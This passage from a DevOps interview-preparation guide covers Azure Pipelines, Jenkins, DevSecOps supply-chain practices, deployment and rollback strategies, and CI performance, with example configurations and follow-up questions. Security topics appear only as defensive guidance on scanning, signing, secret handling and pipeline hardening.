**Use `resources.pipelines` with a `trigger` so a pipeline runs when another completes, and consumes its artifacts. Use `resources.repositories` for multi-repo checkout.**

```yaml
resources:
  pipelines:
    - pipeline: build
      source: orders-ci
      trigger:
        branches: { include: [main] }
steps:
  - download: build
    artifact: drop
```

> **Follow-up trap:** "How do you know which build version you're deploying?" `$(resources.pipeline.build.runName)` / `runID` — log and tag the deployment with it for traceability.

### Q43. Classic release pipelines vs YAML?
**Level:** Basic

**Classic releases are UI-configured with visual stages and approvals. YAML is pipeline as code with environments and checks. Microsoft's direction is YAML. Classic still works but new features land in YAML.**

> **Follow-up trap:** "How do you migrate?" Export each classic task to YAML ("View YAML" on tasks), recreate stages as YAML stages with deployment jobs, move approvals to environment checks, and move variables to variable groups.

### Q44. How do you handle secure files and certificates in Azure Pipelines?
**Level:** Intermediate

**Upload them to Library → Secure files (encrypted, permission-controlled) and use `DownloadSecureFile@1`, which places them in a temp path deleted after the job. Better: keep certificates in Key Vault and fetch them at runtime.**

```yaml
- task: DownloadSecureFile@1
  name: kubeconfig
  inputs: { secureFile: aks-prod.kubeconfig }
- script: kubectl --kubeconfig $(kubeconfig.secureFilePath) get nodes
```

> **Follow-up trap:** "Is a long-lived kubeconfig a good idea?" No. Prefer a Kubernetes service connection using Azure RBAC/WIF, or `az aks get-credentials` with the pipeline identity and kubelogin.

---

## 4. Jenkins

### Q45. Explain the Jenkins architecture (controller and agents).
**Level:** Basic

**The controller (formerly "master") stores configuration, schedules builds, serves the UI and manages plugins and credentials. Agents connect to it (inbound TCP/WebSocket or via SSH) and execute the builds on their executors. Builds should run on agents, not on the controller.**

Agent types: static VMs, Docker agents, cloud agents spun up on demand (Kubernetes plugin, EC2 plugin, Azure VM agents).

> **Follow-up trap:** "Why set the controller's executors to 0?" A build running on the controller has access to `JENKINS_HOME`, including encrypted credentials and the keys to decrypt them. A malicious or careless Jenkinsfile can read everything.

### Q46. Declarative vs scripted pipeline?
**Level:** Basic

**Declarative pipelines use a fixed structure (`pipeline { agent; stages; post }`) that is validated before running, easier to read and supports `when`, `options`, `parallel` and restart-from-stage. Scripted pipelines are plain Groovy (`node { }`) — fully flexible but harder to maintain. Prefer declarative, with `script { }` blocks or shared libraries for complex logic.**

```groovy
// Scripted
node('linux') {
  stage('Build') { sh 'mvn -B package' }
}
```

> **Follow-up trap:** "Is Groovy in a Jenkinsfile running on the agent?" No. Pipeline Groovy is interpreted by the controller (CPS). Only `sh`/`bat` steps run on the agent. Heavy Groovy logic (parsing big JSON, loops) burdens the controller — push that work into shell steps.

### Q47. Write a declarative Jenkinsfile for build, test, scan, push and deploy.
**Level:** Intermediate

```groovy
pipeline {
  agent {
    kubernetes {
      yaml '''
        apiVersion: v1
        kind: Pod
        spec:
          containers:
            - name: maven
              image: maven:3.9-eclipse-temurin-21
              command: ["sleep"]
              args: ["infinity"]
            - name: kaniko
              image: gcr.io/kaniko-project/executor:debug
              command: ["sleep"]
              args: ["infinity"]
      '''
    }
  }
  options {
    timeout(time: 30, unit: 'MINUTES')
    disableConcurrentBuilds()
    buildDiscarder(logRotator(numToKeepStr: '30'))
  }
  environment {
    IMAGE = "registry.example.com/orders:${env.GIT_COMMIT.take(7)}"
  }
  stages {
    stage('Test') {
      steps {
        container('maven') { sh 'mvn -B verify' }
      }
      post { always { junit 'target/surefire-reports/*.xml' } }
    }
    stage('Build & Push') {
      steps {
        container('kaniko') {
          sh '/kaniko/executor --context . --destination $IMAGE'
        }
      }
    }
    stage('Deploy Prod') {
      when { branch 'main' }
      input { message 'Deploy to prod?'; submitter 'release-managers' }
      steps {
        withCredentials([file(credentialsId: 'kubeconfig-prod', variable: 'KUBECONFIG')]) {
          sh 'helm upgrade --install orders charts/orders --set image.tag=${IMAGE##*:} --wait --atomic'
        }
      }
    }
  }
  post {
    failure { slackSend channel: '#deploys', message: "Failed: ${env.JOB_NAME} #${env.BUILD_NUMBER}" }
  }
}
```

> **Follow-up trap:** "`input` inside a stage holds an agent while waiting for approval. Fix?" Use the stage-level `input` directive (as above), which runs before the agent is allocated, or put `agent none` at the top and allocate agents per stage. Also add a `timeout` around approvals.

### Q48. What are Jenkins shared libraries?
**Level:** Intermediate

**A shared library is a Git repo of reusable pipeline code, loaded with `@Library`. `vars/` holds global steps (`vars/buildService.groovy` becomes `buildService()`), `src/` holds Groovy classes, `resources/` holds files read with `libraryResource`.**

```
shared-lib/
├── vars/buildService.groovy
├── src/org/acme/Docker.groovy
└── resources/templates/pod.yaml
```
```groovy
// vars/buildService.groovy
def call(Map cfg) {
  pipeline {
    agent any
    stages {
      stage('Test') { steps { sh "make test SERVICE=${cfg.name}" } }
    }
  }
}
```
```groovy
// Jenkinsfile in each service
@Library('acme-shared@v2.4.0') _
buildService(name: 'orders')
```

> **Follow-up trap:** "Trusted vs untrusted libraries?" Global libraries configured by admins run *outside* the Groovy sandbox (they can do anything). Pin them to a tag and protect the repo like production code, because a change there runs in every pipeline.

### Q49. How are credentials managed in Jenkins?
**Level:** Intermediate

**The Credentials plugin stores secrets (username/password, secret text, SSH keys, files, certificates) encrypted in `JENKINS_HOME`, scoped globally or to folders. Pipelines access them only via `withCredentials` or `environment { X = credentials('id') }`, and they're masked in logs.**

```groovy
withCredentials([usernamePassword(credentialsId: 'registry', usernameVariable: 'U', passwordVariable: 'P')]) {
  sh 'echo "$P" | docker login -u "$U" --password-stdin registry.example.com'
}
```
Better: external secret providers (HashiCorp Vault plugin, AWS Secrets Manager / Azure Key Vault credential providers) or OIDC from Jenkins to the cloud.

> **Follow-up trap:** "Why single quotes in `sh '...$P...'`?" With double quotes Groovy interpolates the secret into the command string, so it can leak in process listings and Jenkins warns about it. Single quotes let the shell read the env variable.

### Q50. What are the risks of Jenkins plugins and how do you manage them?
**Level:** Intermediate

**Most Jenkins functionality and most Jenkins vulnerabilities come from plugins. Install as few as possible, pin versions with a `plugins.txt`, test upgrades in a staging controller, and follow Jenkins security advisories.**

```bash
jenkins-plugin-cli --plugin-file plugins.txt   # baked into a custom controller image
```

> **Follow-up trap:** "Upgrading one plugin broke the controller. How do you avoid that?" Build the controller as an immutable image (controller + pinned plugins + JCasC) and roll forward or back by image tag instead of clicking "update all".

### Q51. What is Jenkins Configuration as Code (JCasC)?
**Level:** Intermediate

**JCasC defines the controller's configuration (security realm, authorisation, clouds, credentials references, tools, shared libraries) in YAML, so a controller can be rebuilt from Git.**

```yaml
jenkins:
  systemMessage: "Managed by JCasC"
  numExecutors: 0
  securityRealm:
    oic: { ... }          # SSO
  authorizationStrategy:
    roleBased: { ... }
unclassified:
  globalLibraries:
    libraries:
      - name: acme-shared
        defaultVersion: v2.4.0
        retriever:
          modernSCM:
            scm:
              git: { remote: https://github.com/acme/jenkins-shared.git }
```
Jobs themselves come from Multibranch / Organization Folders or Job DSL.

> **Follow-up trap:** "What still needs backup with JCasC?" Build history, credentials (if stored in Jenkins) and job state in `JENKINS_HOME`. Config is reproducible, but data isn't.

### Q52. Multibranch pipelines and webhooks?
**Level:** Basic

**A Multibranch Pipeline job scans a repo and creates a sub-job per branch and PR that has a Jenkinsfile. Webhooks from GitHub/GitLab/Bitbucket trigger builds instantly instead of polling.**

> **Follow-up trap:** "Why avoid SCM polling?" Every poll is a Git request per job per interval — at scale it hammers the Git server and the controller, and adds latency.

### Q53. How do you run stages in parallel and share files between them?
**Level:** Intermediate

**Use `parallel` inside a stage (or `matrix`). Each parallel branch may run on a different agent, so share files with `stash`/`unstash` (small files) or an artifact repository (large files).**

```groovy
stage('Tests') {
  parallel {
    stage('Unit')        { steps { sh 'make unit' } }
    stage('Integration') { steps { sh 'make integration' } }
    stage('Lint')        { steps { sh 'make lint' } }
  }
}
```
`failFast true` aborts the others when one branch fails.

> **Follow-up trap:** "Why not stash a 2 GB build output?" Stash goes through the controller and is meant for small files. Large stashes slow the controller. Push to Nexus/Artifactory/S3 instead.

### Q54. How do you run Jenkins agents on Kubernetes?
**Level:** Intermediate

**The Kubernetes plugin creates an ephemeral pod per build from a pod template (one container per tool), runs the build, and deletes the pod. You get clean environments and elastic capacity.**

> **Follow-up trap:** "How do you build Docker images in a pod without Docker-in-Docker privileged mode?" Use Kaniko, Buildah (rootless) or BuildKit in rootless mode. Mounting the node's Docker socket gives the build root on the node.

### Q55. How do you make Jenkins highly available and secure?
**Level:** Advanced

**Open-source Jenkins has no active-active controller HA. Run the controller as a container with `JENKINS_HOME` on persistent storage (EFS/Azure Files/PV), back it up, rebuild from JCasC, and shard large estates into multiple controllers. Security: SSO, role-based authorisation, 0 executors on the controller, CSRF on, agents with minimal credentials, controller behind a private ingress, plugins patched.**

> **Follow-up trap:** "Can two controllers share one `JENKINS_HOME`?" No. That corrupts data. Use separate controllers per team or business unit (CloudBees offers HA options commercially).

### Q56. Jenkins vs GitHub Actions vs Azure DevOps — how do you choose?
**Level:** Intermediate

**Jenkins: maximum flexibility and self-hosting, but you run, patch and secure it. GitHub Actions: best when code is on GitHub, huge marketplace, managed runners, OIDC built in. Azure DevOps: strong for Azure shops and enterprises needing Boards, Repos, Test Plans and resource-level checks in one platform.**

| | Jenkins | GitHub Actions | Azure DevOps |
|---|---|---|---|
| Hosting | Self-managed | SaaS (+ GHES) | SaaS (+ Server) |
| Config | Jenkinsfile (Groovy) | YAML | YAML |
| Reuse | Shared libraries | Reusable workflows, actions | Templates, extends |
| Approvals | `input` step, plugins | Environments | Environment/resource checks |
| Cloud auth | Plugins / OIDC via plugins | Native OIDC | Workload identity federation |
| Ops burden | High | Low | Low |

> **Follow-up trap:** "Migrating 500 Jenkins jobs to Actions — how?" Inventory jobs, group them by pattern, build reusable workflows for each pattern, use GitHub Actions Importer to convert, migrate team by team, and run both in parallel until parity.

---

## 5. DevSecOps & Software Supply Chain

### Q57. What security stages belong in a CI/CD pipeline?
**Level:** Intermediate

**Pre-commit secret scanning → SAST + secret scan + SCA on every PR → IaC scan (Terraform/K8s/Helm) → container image scan → SBOM generation → image signing + provenance → policy check at deploy (admission control) → DAST against staging → runtime security and continuous image re-scanning in prod.**

| Stage | What it finds | Tools |
|---|---|---|
| Secret scanning | Keys/tokens in code | gitleaks, GitHub secret scanning + push protection, TruffleHog |
| SAST | Bugs in your code (SQLi, XSS, unsafe deserialisation) | CodeQL, Semgrep, SonarQube |
| SCA | Vulnerable/licensed open-source dependencies | Dependabot, Snyk, OWASP Dependency-Check, Trivy, Grype |
| IaC scan | Misconfigured cloud/K8s | Checkov, Trivy config, KICS, tfsec (now Trivy) |
| Image scan | OS/package CVEs in images | Trivy, Grype, Microsoft Defender, Amazon Inspector |
| DAST | Runtime vulnerabilities in the running app | OWASP ZAP, Burp |
| Policy | Org rules at deploy | OPA/Gatekeeper, Kyverno, Conftest |

> **Follow-up trap:** "The scanner reports 300 CVEs. Do you block the build?" Not on everything — teams will disable the scanner. Block on critical/high with a fix available (`--ignore-unfixed`), in reachable code where tools support it, with a time-boxed exceptions file. Track the rest.

### Q58. SAST vs DAST vs IAST vs SCA?
**Level:** Basic

**SAST analyses source code without running it (early, may have false positives). DAST attacks the running application from outside (finds runtime/config issues, needs a deployed env). IAST instruments the running app to observe it during tests. SCA checks third-party dependencies against vulnerability databases and licences.**

> **Follow-up trap:** "Which finds a missing security header or a misconfigured TLS?" DAST — SAST can't see server configuration.

### Q59. How do you add image scanning to a pipeline?
**Level:** Intermediate

**Scan after build and before push (or before promotion), fail on critical/high fixable vulnerabilities, and upload results (SARIF) to the code scanning dashboard. Re-scan images in the registry regularly because new CVEs appear after build.**

```yaml
- name: Scan image
  uses: aquasecurity/trivy-action@0.28.0   # pin to a SHA in practice
  with:
    image-ref: ghcr.io/acme/orders:${{ github.sha }}
    severity: CRITICAL,HIGH
    ignore-unfixed: true
    exit-code: "1"
    format: sarif
    output: trivy.sarif
- uses: github/codeql-action/upload-sarif@v3
  if: always()
  with: { sarif_file: trivy.sarif }
```

> **Follow-up trap:** "How do you reduce image CVEs structurally rather than chasing them?" Smaller base images (distroless, Alpine, Chainguard/Wolfi, Azure Linux), multi-stage builds, and automated base-image updates with Renovate.

### Q60. What is an SBOM and how do you generate it?
**Level:** Intermediate

**A Software Bill of Materials is a machine-readable list of every component and version in an artifact, in SPDX or CycloneDX format. It lets you answer "are we affected by CVE-X?" in minutes, and is increasingly required by customers and regulation.**

```bash
syft ghcr.io/acme/orders:1.8.0 -o cyclonedx-json > sbom.cdx.json
grype sbom:sbom.cdx.json --fail-on high
# attach SBOM to the image as a signed attestation
cosign attest --yes --type cyclonedx --predicate sbom.cdx.json ghcr.io/acme/orders@sha256:...
```
`docker buildx build --sbom=true --provenance=mode=max` also produces SBOM and provenance attestations.

> **Follow-up trap:** "Where do you keep SBOMs?" Next to the artifact in the registry (as OCI attestations) and in an SBOM inventory (e.g. Dependency-Track) that continuously re-checks them against new CVEs.

### Q61. How does image signing with cosign work (keyless)?
**Level:** Advanced

**Keyless cosign (Sigstore): the CI job uses its OIDC identity to get a short-lived certificate from Fulcio, signs the image digest, and records the signature in the Rekor transparency log. Verification checks that the signature came from the expected identity (repo/workflow) and issuer — there are no long-lived signing keys.**

```yaml
permissions:
  id-token: write
  packages: write
steps:
  - uses: sigstore/cosign-installer@v3
  - run: cosign sign --yes ghcr.io/acme/orders@${{ steps.build.outputs.digest }}
```
```bash
cosign verify ghcr.io/acme/orders@sha256:... \
  --certificate-identity-regexp '^https://github.com/acme/orders/.github/workflows/release.yml@refs/heads/main$' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
```
Enforce at deploy with Kyverno `verifyImages`, Sigstore policy-controller, or Ratify + Gatekeeper (common on AKS with Notation signatures).

> **Follow-up trap:** "Why sign the digest and not the tag?" Tags are mutable. A signature on `:1.8.0` means nothing if the tag is moved to another image. Sign and deploy by digest.

### Q62. What is SLSA and build provenance?
**Level:** Advanced

**SLSA (Supply-chain Levels for Software Artifacts) is a framework of build integrity levels. Provenance is a signed attestation saying which source commit, build platform and workflow produced an artifact. SLSA Build L1 = provenance exists; L2 = signed provenance from a hosted build platform; L3 = a hardened build platform where the build can't forge its own provenance.**

```yaml
- uses: actions/attest-build-provenance@v2
  with:
    subject-name: ghcr.io/acme/orders
    subject-digest: ${{ steps.build.outputs.digest }}
    push-to-registry: true
```
```bash
gh attestation verify oci://ghcr.io/acme/orders@sha256:... --owner acme
```

> **Follow-up trap:** "Which attack does provenance stop?" Someone pushing an image built on a laptop (or a compromised machine) straight to the registry. The admission policy rejects it because there's no valid provenance from the trusted CI workflow.

### Q63. What is policy as code in pipelines?
**Level:** Intermediate

**Rules written as code (OPA/Rego, Kyverno, Sentinel, Checkov custom policies) and evaluated automatically: in CI against plans/manifests (shift left) and at admission in the cluster (enforcement). Examples: no `:latest`, resource limits required, images only from approved registries, must be signed, no privileged pods.**

```bash
conftest test k8s/ --policy policy/     # CI
```
```yaml
# Kyverno: require signed images in prod
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata: { name: require-signed-images }
spec:
  validationFailureAction: Enforce
  rules:
    - name: verify
      match: { any: [ { resources: { kinds: [Pod], namespaces: [prod] } } ] }
      verifyImages:
        - imageReferences: ["ghcr.io/acme/*"]
          attestors:
            - entries:
                - keyless:
                    issuer: https://token.actions.githubusercontent.com
                    subject: "https://github.com/acme/*/.github/workflows/release.yml@refs/heads/main"
```

> **Follow-up trap:** "If CI already checks policy, why enforce at admission?" CI can be bypassed (kubectl from a laptop, a pipeline that skips the step). Admission control is the last line that can't be skipped.

### Q64. A secret was committed and pushed to GitHub. What do you do?
**Level:** Intermediate

**1) Revoke/rotate the secret immediately — assume it's already harvested (bots scan public GitHub within minutes). 2) Check logs for misuse (CloudTrail, Entra sign-ins). 3) Remove it from code and from history (git filter-repo / BFG), force-push, and ask GitHub support to purge cached views if needed. 4) Prevent recurrence: push protection, pre-commit gitleaks, secrets from a vault/OIDC instead of static keys.**

```bash
git filter-repo --replace-text <(echo 'AKIAXXXXXXXXXXXXXXXX==>REMOVED')
git push --force --all && git push --force --tags
```

> **Follow-up trap:** "We deleted it in the next commit within 30 seconds. Still need to rotate?" Yes. It's in history, in forks, in clones and possibly already scraped. Rewriting history is cleanup, not remediation. Rotation is the remediation.

### Q65. How do you manage secrets in pipelines properly?
**Level:** Intermediate

**Prefer no secrets at all: OIDC/workload identity to the cloud. For the rest, store them in a vault (Key Vault, Secrets Manager, HashiCorp Vault), fetch at runtime with least privilege, scope per environment, never echo them, and never bake them into images or artifacts.**

> **Follow-up trap:** "Masking protects the logs, right?" Only exact matches. Base64-encoded or partially printed secrets aren't masked. Don't print secrets in any form.

### Q66. How do you protect against dependency confusion and malicious packages?
**Level:** Advanced

**Pull through an internal proxy registry (Artifactory, Nexus, Azure Artifacts upstreams, CodeArtifact), reserve/scope your internal package names (npm `@acme/` scope), commit lockfiles and install with `npm ci`/`--frozen-lockfile`, verify checksums, and run SCA plus malicious-package detection.**

> **Follow-up trap:** "What is dependency confusion?" An attacker publishes a public package with the same name as your internal one and a higher version. A misconfigured resolver prefers the public one and runs its install script in your CI.

### Q67. Who should be able to change pipelines, and how do you secure the pipeline itself?
**Level:** Advanced

**Treat pipelines as production code: CODEOWNERS on workflow/template files, protected branches, required reviews, required central templates, least-privilege tokens, OIDC per environment, ephemeral runners, pinned actions/plugins, and audit logs.**

> **Follow-up trap:** "What's 'poisoned pipeline execution'?" An attacker modifies the pipeline definition (or a script/Makefile it calls) in a PR so that the CI system runs their code with the pipeline's credentials. Defence: untrusted PRs run with no secrets, and privileged jobs only run from protected branches.

---

## 6. Deployment, Release & Rollback

### Q68. Compare deployment strategies.
**Level:** Intermediate

**Recreate (stop all, start new — downtime), Rolling (replace instances gradually — K8s default), Blue-Green (two full environments, switch traffic at once — instant rollback, double cost), Canary (send a small % of traffic to the new version, increase while metrics are healthy), A/B (route by user attributes for experiments), Shadow (mirror traffic to the new version, responses discarded).**

| Strategy | Downtime | Rollback speed | Cost | Risk exposure |
|---|---|---|---|---|
| Recreate | Yes | Slow (redeploy) | Low | All users |
| Rolling | No | Medium | Low | Grows gradually, mixed versions |
| Blue-Green | No | Instant (switch back) | 2x during deploy | All users at switch |
| Canary | No | Fast (shift traffic back) | Low–medium | Small % first |
| Shadow | No | N/A | 2x compute | None (no user responses) |

Tools: Kubernetes rolling updates, Argo Rollouts / Flagger (canary, blue-green with metric analysis), service mesh or Gateway API traffic splitting, AWS CodeDeploy, ALB weighted target groups.

> **Follow-up trap:** "Both blue-green and canary run two versions at once. What must be true of the database?" Schema changes must be backward compatible with both versions (expand/contract), otherwise the old version breaks or rollback is impossible.

### Q69. What rollback strategies do you use?
**Level:** Intermediate

**Redeploy the previous known-good immutable artifact (or `helm rollback` / `kubectl rollout undo` / revert the GitOps commit), switch traffic back (blue-green/canary), or turn off a feature flag. Roll forward with a fix when rollback isn't possible (irreversible migrations).**

```bash
kubectl rollout undo deployment/orders -n prod
helm rollback orders 41 -n prod
git revert <commit> && git push      # GitOps: ArgoCD syncs the previous version
```
Automate it: Argo Rollouts analysis aborts the canary when error rate or latency SLOs are breached.

> **Follow-up trap:** "With ArgoCD auto-sync, you run `kubectl rollout undo`. What happens?" ArgoCD sees drift from Git and re-syncs the bad version. In GitOps, roll back in Git (revert), or use ArgoCD's rollback with auto-sync disabled.

### Q70. How do you handle database migrations in CD?
**Level:** Advanced

**Use versioned migrations (Flyway, Liquibase, EF Core, Alembic) run as a separate pipeline step or a Kubernetes Job/Helm pre-upgrade hook before the app rolls out, and follow expand → migrate → contract so every migration is compatible with the old and new app versions.**

Expand/contract for renaming a column:
1. Expand: add the new column; app writes both, reads old.
2. Backfill data.
3. App reads new column.
4. Contract (a later release): drop the old column.

> **Follow-up trap:** "Why not run migrations at app startup?" With 10 replicas, 10 pods race to migrate at once, and a slow migration fails liveness probes and crash-loops the rollout. Run it once, before the rollout, with a lock.

### Q71. Deploy vs release — what are feature flags for?
**Level:** Intermediate

**Deploy = code is running in production. Release = users can see the feature. Feature flags separate the two: ship dark, enable for internal users, then a percentage, then everyone, and disable instantly without a redeploy.**

Tools: LaunchDarkly, Unleash, Flagsmith, OpenFeature SDK standard, Azure App Configuration feature manager, AWS AppConfig.

> **Follow-up trap:** "What's the downside of flags?" Flag debt: stale flags multiply code paths and test combinations. Give flags owners and expiry dates, and remove them after rollout.

### Q72. Push-based CD vs GitOps (pull-based)?
**Level:** Intermediate

**Push: the pipeline has cluster credentials and runs `kubectl`/`helm` against the cluster. GitOps: the pipeline only updates a Git repo (image tag), and an in-cluster agent (ArgoCD, Flux) pulls and reconciles continuously. GitOps removes cluster credentials from CI, gives drift correction and Git as the audit log.**

```yaml
# CI step in GitOps: bump the tag, the cluster pulls the change
- run: |
    yq -i '.image.tag = "${{ github.sha }}"' envs/staging/orders/values.yaml
    git commit -am "orders: ${{ github.sha }} -> staging" && git push
```

> **Follow-up trap:** "How do you promote from staging to prod in GitOps?" A PR that changes the prod values file to the same digest that passed staging (automated by the pipeline or Argo CD Image Updater / Kargo), with review as the approval gate.

### Q73. How do you promote an artifact across environments?
**Level:** Intermediate

**Promote the same digest through environments with gates between them: automated tests in dev, integration and performance tests in staging, approval plus change window for prod. Record which version is in which environment.**

> **Follow-up trap:** "Separate registries per environment?" Some orgs copy (not rebuild) the image to a prod registry on promotion with `crane copy` / `az acr import`. The digest stays identical, and prod clusters can only pull from the prod registry.

### Q74. What are the DORA metrics?
**Level:** Basic

**Deployment frequency, lead time for changes (commit → production), change failure rate, and time to restore service (failed deployment recovery time). The first two measure throughput; the last two measure stability. Recent DORA reports also add rework rate.**

> **Follow-up trap:** "How do you improve lead time without hurting change failure rate?" Smaller batches, trunk-based development, automated tests and progressive delivery. Small changes are both faster and safer.

### Q75. How do you do post-deployment verification?
**Level:** Intermediate

**Run smoke tests against the new version, watch golden signals (error rate, latency, saturation) against SLOs for a bake period, and automatically roll back or halt promotion if they degrade.**

```yaml
# Argo Rollouts analysis (excerpt)
metrics:
  - name: success-rate
    interval: 1m
    failureLimit: 2
    successCondition: result[0] >= 0.99
    provider:
      prometheus:
        address: http://prometheus.monitoring:9090
        query: |
          sum(rate(http_requests_total{app="orders",code!~"5.."}[2m]))
          / sum(rate(http_requests_total{app="orders"}[2m]))
```

> **Follow-up trap:** "Pipeline succeeded, but users see errors. How?" "Deployed" isn't "healthy". Readiness probes passed but a dependency or config is wrong. Without post-deploy checks tied to real traffic metrics, the pipeline can't know.

---

## 7. Pipeline Optimisation, Monorepos & Scenarios

### Q76. The pipeline takes 45 minutes. How do you speed it up?
**Level:** Intermediate

**Measure first (find the slowest stages), then: run independent jobs in parallel, cache dependencies and Docker layers, shard tests, run only what changed (path filters, Nx/Bazel/Turborepo affected graphs), use bigger or warm runners, fail fast, move slow suites out of the PR path, and build smaller images.**

Checklist:
- Dependency caching keyed on lockfiles.
- Docker: order layers (deps before source), `.dockerignore`, BuildKit cache (`type=gha`/`type=registry`), multi-stage builds.
- Test sharding: `jest --shard=1/4`, `pytest -n auto`, split by timing data.
- Remove duplicate work (don't build in every job — build once, pass artifacts).
- Shallow clones (`fetch-depth: 1`) unless you need history.

> **Follow-up trap:** "We added caching but it's not faster. Why?" Cache key changes every run (includes a timestamp or the SHA), cache restore is slower than the download, or the cache is huge. Check hit rates and sizes.

### Q77. How do you design CI for a monorepo?
**Level:** Advanced

**Build and test only what's affected by a change using a dependency graph (Nx, Turborepo, Bazel, Pants, or path filters with explicit dependency mapping), run affected projects as a dynamic matrix, use remote caching, and keep one aggregate required check.**

Key points:
- Map shared libraries to their consumers: a change in `libs/common` must rebuild every service that uses it.
- Version and deploy services independently even though they share a repo.
- CODEOWNERS per directory for reviews.

> **Follow-up trap:** "Path filters only — what's the bug?" A change to a shared library or the root build config doesn't trigger the services that depend on it. Path filters don't understand dependencies; graph-based tools do.

### Q78. How do you deal with flaky tests?
**Level:** Intermediate

**Detect them (track pass/fail per test over runs, rerun failures to confirm), quarantine them (move out of the blocking suite with a ticket and owner), fix the root cause (shared state, timing/sleeps, test order dependence, external services), and don't paper over them with blanket retries.**

Common causes: hard-coded sleeps instead of waiting for conditions, tests sharing a database, dependence on time zones or dates, parallel tests using the same ports, real network calls.

> **Follow-up trap:** "Why not just retry failed tests 3 times?" It hides real intermittent bugs (race conditions in production code) and slows pipelines. Use retries only as a temporary measure with reporting, so flakes are visible.

### Q79. A pipeline fails intermittently with no code change. How do you debug it?
**Level:** Intermediate

**Compare failing and passing runs: same commit? same runner image? same dependency versions? Look for unpinned dependencies or base images (`latest`), rate limits (Docker Hub pulls, API throttling), resource exhaustion on runners (disk, memory), network timeouts, and test flakiness. Enable debug logging and rerun.**

```yaml
# GitHub Actions: debug logging for a rerun
# set repository secret/variable ACTIONS_STEP_DEBUG=true
```

> **Follow-up trap:** "Docker Hub `toomanyrequests` errors in CI?" Anonymous pull rate limits. Authenticate to Docker Hub, use a pull-through cache (ECR/ACR cache rules, Artifactory), or mirror base images to your own registry.

### Q80. Docker image builds in CI are slow. How do you speed them up?
**Level:** Intermediate

**Use BuildKit with a remote layer cache, order Dockerfile instructions from least to most frequently changing, copy dependency manifests before source, use cache mounts for package managers, use multi-stage builds, and a good `.dockerignore`.**

```dockerfile
# syntax=docker/dockerfile:1
FROM node:22-alpine AS deps
WORKDIR /app
COPY package.json package-lock.json ./
RUN --mount=type=cache,target=/root/.npm npm ci --omit=dev

FROM node:22-alpine
WORKDIR /app
COPY --from=deps /app/node_modules ./node_modules
COPY . .
USER node
CMD ["node", "server.js"]
```
```yaml
- uses: docker/build-push-action@v6
  with:
    cache-from: type=registry,ref=ghcr.io/acme/orders:buildcache
    cache-to: type=registry,ref=ghcr.io/acme/orders:buildcache,mode=max
```

> **Follow-up trap:** "Why is the cache always missing on ephemeral runners?" The local layer cache disappears with the runner. You need an external cache backend (registry, `gha`, S3/Azure Blob).

### Q81. A bad deployment broke production. Walk through your response.
**Level:** Intermediate

**Mitigate first, investigate later: stop further rollouts, roll back to the last good version (or flip the feature flag), confirm recovery through metrics, communicate status, then run a blameless postmortem and add the missing test, gate or alert to the pipeline.**

> **Follow-up trap:** "Why roll back before finding the root cause?" Every minute of debugging is user impact. Rollback is a known-safe action; root cause analysis can happen on the old version or in staging.

### Q82. How do you handle approvals without slowing delivery?
**Level:** Intermediate

**Automate the evidence (tests, scans, policy checks, change record) so approval is quick, require human approval only for production (or high-risk changes), use small batches, and replace manual CAB meetings with automated change records and risk-based policies.**

> **Follow-up trap:** "Audit says every prod change needs approval. Is continuous deployment possible?" Yes: a reviewed and approved PR *is* the approval (four-eyes principle) if branch protection enforces it and the pipeline guarantees that only that reviewed commit reaches prod. Document this as the control.

### Q83. How do you version and release shared libraries and Helm charts in CI?
**Level:** Intermediate

**Use semver with automated release tooling (release-please, semantic-release), publish to an artifact repository (npm/Maven/NuGet feed, OCI registry for Helm charts), never overwrite a published version, and let consumers update through Renovate/Dependabot PRs.**

```bash
helm package charts/orders --version 1.8.0 --app-version 1.8.0
helm push orders-1.8.0.tgz oci://ghcr.io/acme/charts
```

> **Follow-up trap:** "Chart version vs appVersion?" `version` is the chart's own version (bump on any chart change). `appVersion` is the application version it deploys. They can differ.

### Q84. What would you put in a pipeline for infrastructure (Terraform) vs applications?
**Level:** Intermediate

**Infra: fmt/validate/lint → IaC scan → plan with a read-only role → plan posted on PR → policy check (OPA/Sentinel, no destroys) → apply on merge with approval, serialised per state. Apps: build → test → scan → image → sign → deploy progressively. Keep them in separate pipelines with separate identities and blast radius.**

> **Follow-up trap:** "Should the app pipeline be able to change infrastructure?" Not shared infrastructure. App teams can own app-specific infra (a queue, a bucket) through modules in their own state, but network, cluster and IAM foundations stay with the platform pipeline.

### Q85. Design a CI/CD system for a microservices platform end-to-end.
**Level:** Advanced

**One-liner: every service gets a standard, template-driven pipeline that builds once, tests, scans, signs and publishes an immutable image; deployments happen through GitOps with progressive delivery, policy enforcement at admission and automatic rollback on SLO breach — and cloud access everywhere uses OIDC, never static keys.**

**1. Repositories and branching**
- One repo per service (or a monorepo with affected-graph builds), trunk-based development, short-lived branches, protected `main` with required reviews and checks, CODEOWNERS.
- A separate GitOps "environments" repo (or folder) holding Helm values / Kustomize overlays per environment.
- A platform repo for Terraform (network, clusters, IAM, databases) with its own pipeline.

**2. Standard pipeline from central templates**
Teams call a versioned reusable workflow (GitHub) or `extends` template (Azure DevOps) — security stages can't be removed:

```yaml
# service repo: .github/workflows/ci.yml
on:
  pull_request:
  push:
    branches: [main]
jobs:
  pipeline:
    uses: acme/platform-workflows/.github/workflows/service.yml@v5
    with:
      service: orders
      language: java
    secrets: inherit
```

**3. CI stages (on every PR, under ~10 minutes)**
1. Lint, unit tests, coverage on new code.
2. SAST (CodeQL/Semgrep), secret scan, SCA (dependency review).
3. Build the image once with BuildKit cache, multi-stage, non-root, minimal base.
4. Image scan (Trivy) — block critical/high fixable.
5. Contract tests (Pact) against consumers/providers; integration tests with Testcontainers.
6. Helm lint + Kubeconform + Conftest/Kyverno CLI on rendered manifests.

**4. On merge to main**
1. Re-run the build, tag the image with semver + `sha-<commit>`, push to the registry (immutable tags).
2. Generate SBOM (Syft), sign with cosign keyless, attach SLSA provenance.
3. Open/commit a change in the GitOps repo setting `image.digest` for **dev**.

**5. Deployment (GitOps)**
- ArgoCD (ApplicationSets per service × environment) syncs dev automatically.
- Admission control (Kyverno/Gatekeeper) verifies signatures and provenance, enforces policies (no root, limits set, approved registries).
- Automated E2E smoke tests + DAST (ZAP baseline) run against dev/staging.
- Promotion to staging and prod = PR in the GitOps repo with the *same digest* (automated by the pipeline or Kargo), prod needs approval and respects change windows.
- Argo Rollouts canary in prod: 5% → 25% → 50% → 100%, Prometheus analysis on error rate and p99 latency; automatic abort and rollback on breach.

**6. Data and config**
